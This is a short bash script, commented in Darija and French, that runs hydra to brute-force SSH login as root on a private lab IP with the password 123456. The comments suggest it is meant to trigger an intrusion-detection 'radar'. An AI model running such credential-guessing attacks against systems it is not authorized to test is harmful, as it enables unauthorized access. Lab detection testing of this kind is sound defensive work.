#!/bin/bash
# سكريبت لتجربة هجوم Brute Force SSH

TARGET_IP="192.168.1.10" # IP ديال الضحية

echo "🚀 [HOSSIN-ATTACK] Démarrage de l'attaque SSH Brute Force sur $TARGET_IP..."

# محاولة تخمين الباسورد بسرعة كبيرة (باش الرادار يفيق)
sudo hydra -l root -p 123456 -t 4 ssh://$TARGET_IP -V